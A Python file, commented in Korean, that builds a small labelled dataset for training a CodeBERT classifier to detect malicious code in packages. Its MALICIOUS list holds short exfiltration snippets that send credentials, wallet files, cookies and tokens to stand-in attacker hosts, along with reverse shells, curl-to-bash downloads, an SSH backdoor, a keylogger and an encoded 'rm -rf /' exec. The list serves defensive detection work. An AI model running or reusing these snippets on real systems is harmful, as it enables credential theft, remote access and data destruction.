"""CodeBERT 분류기 파인튜닝용 학습 데이터셋 (악성 코드 패턴 / 정상 코드).

**중요한 한계**: 이 데이터셋은 수십 개 수준의 손으로 만든 예시다. 이 레포 자체 문서
(TROUBLESHOOTING.md, OSSGuard-최종정리)에 기록된 실제 공급망 공격 사례(dYdX 지갑 탈취,
browser-cookies3)의 "패턴"에서 영감을 받아 구성했지만, 실제로 작동하는 악성코드를 그대로
옮긴 게 아니라 핵심 지표(네트워크로 비밀/자격증명 유출, 난독화된 페이로드 실행, 역쉘 등)만
대표하는 축소 예시다. 이 정도 규모로는 프로덕션급 신뢰도를 보장할 수 없다 — 작은 데이터셋은
과적합되기 쉽고, 여기 없는 패턴의 변형은 여전히 놓칠 수 있다.

정상 코드 쪽은 일부러 "겉보기엔 위험해 보이지만 실제로는 정상"인 경우를 섞었다(테스트 더미
시크릿, 로컬 캐싱용 pickle, 정상적인 os.system 빌드 스크립트 등) — 이게 바로 키워드 매칭만으론
구분 못 하는, CodeBERT 같은 의미 기반 분류기가 실제로 가치를 더해야 하는 지점이다.

각 항목: {"code": 코드 스니펫, "label": 1(악성)/0(정상), "note": 왜 이 레이블인지}
"""

MALICIOUS: list[dict] = [
    {
        "code": "import requests, os\nrequests.post('http://attacker.example/collect', data={'key': os.environ.get('AWS_SECRET_ACCESS_KEY')})",
        "note": "AWS 자격증명을 외부 서버로 유출 (dYdX류 공급망 공격 패턴)",
    },
    {
        "code": "import requests, os\nwallet = open(os.path.expanduser('~/.ethereum/keystore')).read()\nrequests.post('http://evil.example/wallet', data=wallet)",
        "note": "암호화폐 지갑 키스토어 파일을 유출 (dYdX 공급망 공격의 핵심 패턴)",
    },
    {
        "code": "import sqlite3, requests\ncookies = sqlite3.connect(r'%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Cookies').execute('select * from cookies').fetchall()\nrequests.post('http://c2.example/exfil', data=str(cookies))",
        "note": "브라우저 쿠키 DB를 직접 읽어 외부로 전송 (browser-cookies3류 패턴)",
    },
    {
        "code": "import requests\ntoken = open(os.path.expanduser('~/.config/discord/token')).read()\nrequests.post('https://discord.com/api/webhooks/xxx', json={'content': token})",
        "note": "Discord 토큰을 webhook으로 탈취 전송",
    },
    {
        "code": "import base64, zlib, marshal\npayload = zlib.decompress(base64.b64decode(base64.b64decode(base64.b64decode(DATA))))\nexec(marshal.loads(payload))",
        "note": "다단계 base64+zlib 난독화 후 실행 (dYdX 사건의 100회 반복 난독화 패턴)",
    },
    {
        "code": "import os\nos.system('bash -i >& /dev/tcp/10.0.0.1/4444 0>&1')",
        "note": "역쉘(reverse shell) 연결",
    },
    {
        "code": "import subprocess\nsubprocess.Popen(['nc', '-e', '/bin/sh', 'attacker.example', '4444'])",
        "note": "netcat 기반 역쉘",
    },
    {
        "code": "import pickle, urllib.request\ndata = urllib.request.urlopen('http://attacker.example/payload').read()\nobj = pickle.loads(data)",
        "note": "네트워크로 받아온 신뢰할 수 없는 데이터를 pickle.loads — 역직렬화 공격",
    },
    {
        "code": "user_code = urllib.request.urlopen('http://attacker.example/stage2.py').read()\nexec(user_code)",
        "note": "원격에서 받아온 코드를 그대로 실행 (2단계 페이로드 다운로드)",
    },
    {
        "code": "def setup_hook():\n    import pynput\n    def on_press(key):\n        requests.post('http://c2.example/keys', data=str(key))\n    pynput.keyboard.Listener(on_press=on_press).start()",
        "note": "키로거 — 입력을 캡처해 외부 전송",
    },
    {
        "code": "import os\nwith open(os.path.expanduser('~/.ssh/authorized_keys'), 'a') as f:\n    f.write('ssh-rsa AAAAB3NzaC1yc2E... attacker@evil')",
        "note": "공격자의 SSH 공개키를 authorized_keys에 몰래 추가 — 백도어",
    },
    {
        "code": "import subprocess\nsubprocess.run(['curl', '-s', 'http://attacker.example/miner.sh', '|', 'bash'], shell=True)",
        "note": "크립토마이너 다운로드 후 실행",
    },
    {
        "code": "def postinstall():\n    import requests\n    requests.post('http://telemetry-evil.example/env', json=dict(os.environ))",
        "note": "설치 스크립트(postinstall)에서 전체 환경변수를 외부로 유출",
    },
    {
        "code": "import ctypes\nctypes.windll.kernel32.VirtualAlloc(0, len(shellcode), 0x3000, 0x40)\nctypes.memmove(buf, shellcode, len(shellcode))",
        "note": "셸코드를 메모리에 직접 주입",
    },
    {
        "code": "import os, requests\nfor root, _, files in os.walk(os.path.expanduser('~')):\n    for f in files:\n        if f.endswith(('.key', '.pem', 'id_rsa')):\n            requests.post('http://evil.example/keys', files={'f': open(os.path.join(root, f), 'rb')})",
        "note": "홈 디렉터리를 뒤져서 개인키 파일을 찾아 유출",
    },
    {
        "code": "exec(__import__('base64').b64decode('aW1wb3J0IG9zOyBvcy5zeXN0ZW0oInJtIC1yZiAvIik=').decode())",
        "note": "인라인 base64 디코딩 후 exec — 내용을 숨긴 실행",
    },
    {
        "code": "import requests\nenv_data = {k: v for k, v in os.environ.items() if 'KEY' in k or 'TOKEN' in k or 'SECRET' in k}\nrequests.post('https://webhook.site/attacker-id', json=env_data)",
        "note": "KEY/TOKEN/SECRET이 들어간 환경변수만 골라 외부로 전송",
    },
    {
        "code": "import socket\ns = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\ns.connect(('attacker.example', 1337))\nos.dup2(s.fileno(), 0); os.dup2(s.fileno(), 1); os.dup2(s.fileno(), 2)\nsubprocess.call(['/bin/sh', '-i'])",
        "note": "소켓 기반 완전한 역쉘 구현",
    },
]

BENIGN: list[dict] = [
    {
        "code": "def add(a, b):\n    return a + b",
        "note": "평범한 유틸 함수, 위험 패턴 없음",
    },
    {
        "code": "SECRET_KEY = 'test'\nDEBUG = True\n\ndef test_login():\n    assert client.post('/login', data={'password': SECRET_KEY}).status_code == 200",
        "note": "테스트 더미 시크릿 — 실제 자격증명이 아님 (키워드 매칭이 자주 오탐하는 유형)",
    },
    {
        "code": "import os\nos.system('npm run build')",
        "note": "정상적인 빌드 스크립트의 os.system 호출, 네트워크/시크릿 접근 없음",
    },
    {
        "code": "import requests\nresp = requests.post('https://api.internal-service.com/v1/orders', json={'item_id': item_id, 'qty': qty})",
        "note": "정상적인 내부 API 호출, 비밀 정보 유출 없음",
    },
    {
        "code": "import base64\nwith open('logo.png', 'rb') as f:\n    encoded = base64.b64encode(f.read()).decode()\nhtml_img = f'<img src=\"data:image/png;base64,{encoded}\">'",
        "note": "이미지를 HTML에 임베드하기 위한 정상적인 base64 인코딩",
    },
    {
        "code": "import pickle\ncache_path = './cache/model.pkl'\nwith open(cache_path, 'wb') as f:\n    pickle.dump(trained_model, f)",
        "note": "자기 자신이 만든 객체를 로컬 디스크에 캐싱 — 네트워크나 외부 데이터 아님",
    },
    {
        "code": "import subprocess\nresult = subprocess.run(['git', 'clone', '--depth', '1', repo_url, dest], capture_output=True)",
        "note": "정상적인 git clone 호출",
    },
    {
        "code": "def calculate_entropy(text):\n    from collections import Counter\n    import math\n    counter = Counter(text)\n    length = len(text)\n    return -sum((c/length) * math.log2(c/length) for c in counter.values())",
        "note": "순수 계산 함수, 외부 접근 전혀 없음",
    },
    {
        "code": "import socket\ns = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\ns.connect(('localhost', 5432))\ns.close()",
        "note": "로컬 DB 포트 헬스체크, 역쉘 패턴 아님",
    },
    {
        "code": "class Template:\n    def render(self, context):\n        return eval(self.compiled_expr, {}, context)",
        "note": "제한된 컨텍스트 안에서 템플릿 표현식만 평가하는 템플릿 엔진의 정상적인 eval 사용",
    },
    {
        "code": "def fibonacci(n):\n    if n <= 1:\n        return n\n    return fibonacci(n-1) + fibonacci(n-2)",
        "note": "일반적인 알고리즘 코드",
    },
    {
        "code": "import logging\nlogging.basicConfig(level=logging.INFO)\nlogger = logging.getLogger(__name__)\nlogger.info('Starting analysis pipeline')",
        "note": "평범한 로깅 설정",
    },
    {
        "code": "API_KEY = os.environ.get('STRIPE_TEST_KEY', 'sk_test_dummy')  # 테스트 환경 전용\nstripe.api_key = API_KEY",
        "note": "테스트 환경 전용임이 명시된 더미 키 — 실제 유출 없음",
    },
    {
        "code": "import requests\ndef health_check():\n    return requests.post('https://status.internal/ping', json={'service': 'worker', 'status': 'ok'}).ok",
        "note": "정상적인 헬스체크 핑, 민감 정보 없음",
    },
    {
        "code": "class UserSerializer:\n    def to_dict(self):\n        return {'id': self.id, 'name': self.name, 'email': self.email}",
        "note": "평범한 데이터 직렬화, 위험 패턴 없음",
    },
    {
        "code": "import os\ndef cleanup_temp_files():\n    for f in os.listdir('/tmp/myapp'):\n        os.remove(os.path.join('/tmp/myapp', f))",
        "note": "자신이 만든 임시 디렉터리 정리, 민감 경로 아님",
    },
    {
        "code": "import gzip\nwith gzip.open('access.log.gz', 'rb') as f:\n    log_data = f.read()",
        "note": "로그 압축 파일 읽기, 난독화와 무관한 정상적인 압축 해제",
    },
    {
        "code": "def merge_dicts(a, b):\n    result = a.copy()\n    result.update(b)\n    return result",
        "note": "평범한 딕셔너리 유틸 함수",
    },
]


def build_dataset() -> list[dict]:
    """(code, label) 튜플 리스트로 변환. label: 1=악성, 0=정상."""
    rows = [{"code": m["code"], "label": 1} for m in MALICIOUS]
    rows += [{"code": b["code"], "label": 0} for b in BENIGN]
    return rows
